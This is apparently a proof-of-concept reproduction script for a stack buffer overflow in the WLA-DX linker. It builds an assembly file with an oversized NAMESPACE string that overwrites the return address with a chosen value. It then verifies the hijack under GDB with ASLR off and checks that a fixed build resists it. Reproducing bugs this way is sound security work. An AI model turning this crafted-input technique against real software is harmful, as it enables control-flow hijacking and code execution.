#!/bin/sh
# Read-only reproduction of chosen return-address control in the plain v10.7
# linker. No debugger or harness writes to target memory or registers: the
# chosen bytes come only from the object namespace. ASLR is disabled in GDB,
# so the encoded address is the ASLR-off PIE text address main+0x3037.
set -eu
cd "$(dirname "$0")"
mkdir -p evidence
P=../build-vuln-plain/binaries
V=../build-vuln-asan/binaries
F=../build-fixed-asan/binaries

python3 - <<'PY'
from pathlib import Path
p = Path(".")
hdr = (
    ".MEMORYMAP\nDEFAULTSLOT 0\nSLOT 0 $0000 $4000\n.ENDME\n"
    ".ROMBANKSIZE $4000\n.ROMBANKS 2\n"
)
# 62-byte overrun: offsets 312..317 hold the low six bytes of the chosen
# address; the terminating NUL store writes byte 6 and byte 7 is already 0.
ns = "A" * 256 + "D" * 56 + "7pUUUU"
(p / "probe-retarget.s").write_text(
    hdr + f'.SECTION "S" NAMESPACE "{ns}" FREE\n.db $43\n.ENDS\n'
)
(p / "probe-retarget.link").write_text("[objects]\nprobe-retarget.o\n")
(p / "probe-retarget-fixed.link").write_text(
    "[objects]\nprobe-retarget-fixed.o\n"
)
PY

"$P/wla-6502" -o probe-retarget.o probe-retarget.s
"$F/wla-6502" -o probe-retarget-fixed.o probe-retarget.s

set +e
gdb -q -batch \
  -ex 'set pagination off' -ex 'set disable-randomization on' \
  -ex 'break analyze.c:2156' -ex 'break *0x555555557037' \
  -ex 'run -b probe-retarget.link probe-retarget.bin' \
  -ex 'printf "COPY_TP_INTACT=%d\n", t < p' \
  -ex 'printf "RETARGET_WORD=%p\n", (void *)(*(unsigned long long *)(buf+312))' \
  -ex 'continue' \
  -ex 'printf "RETARGET_HIT=%p\n", $rip' \
  -ex 'continue' \
  --args "$P/wlalink" > evidence/retarget.raw 2>&1
ASAN_OPTIONS=detect_leaks=0 "$V/wlalink" -b probe-retarget.link \
  probe-retarget-vuln.bin > evidence/retarget-vuln.raw 2>&1; RV=$?
ASAN_OPTIONS=detect_leaks=0 "$F/wlalink" -b probe-retarget-fixed.link \
  probe-retarget-fixed.bin > evidence/retarget-fixed.raw 2>&1; RF=$?
"$P/wlalink" -b probe-retarget.link probe-retarget-aslr.bin \
  > evidence/retarget-aslr.raw 2>&1; RA=$?
set -e

grep -E 'COPY_TP_INTACT=|RETARGET_WORD=|RETARGET_HIT=' evidence/retarget.raw \
  > evidence/retarget.log
grep -o 'signal SIGBUS' evidence/retarget.raw >> evidence/retarget.log || true
printf 'VULN_ASAN_RC=%s\nVULN_WRITE=%s\nFIXED_ASAN_RC=%s\nFIXED_REPORT=%s\nFIXED_OUT_BYTES=%s\nASLR_ON_RC=%s\n' \
  "$RV" "$(grep -c 'WRITE of size 1' evidence/retarget-vuln.raw)" \
  "$RF" "$(grep -c AddressSanitizer evidence/retarget-fixed.raw)" \
  "$(wc -c < probe-retarget-fixed.bin)" "$RA" >> evidence/retarget.log

ok=1
for line in COPY_TP_INTACT=1 RETARGET_WORD=0x555555557037 \
  RETARGET_HIT=0x555555557037 signal\ SIGBUS VULN_ASAN_RC=1 VULN_WRITE=1 \
  FIXED_ASAN_RC=0 FIXED_REPORT=0 FIXED_OUT_BYTES=1 ASLR_ON_RC=139; do
  grep -qx "$line" evidence/retarget.log || { echo "MISSING $line"; ok=0; }
done
if [ "$ok" -eq 1 ]; then echo RETARGET_OK; else echo RETARGET_FAIL; exit 1; fi
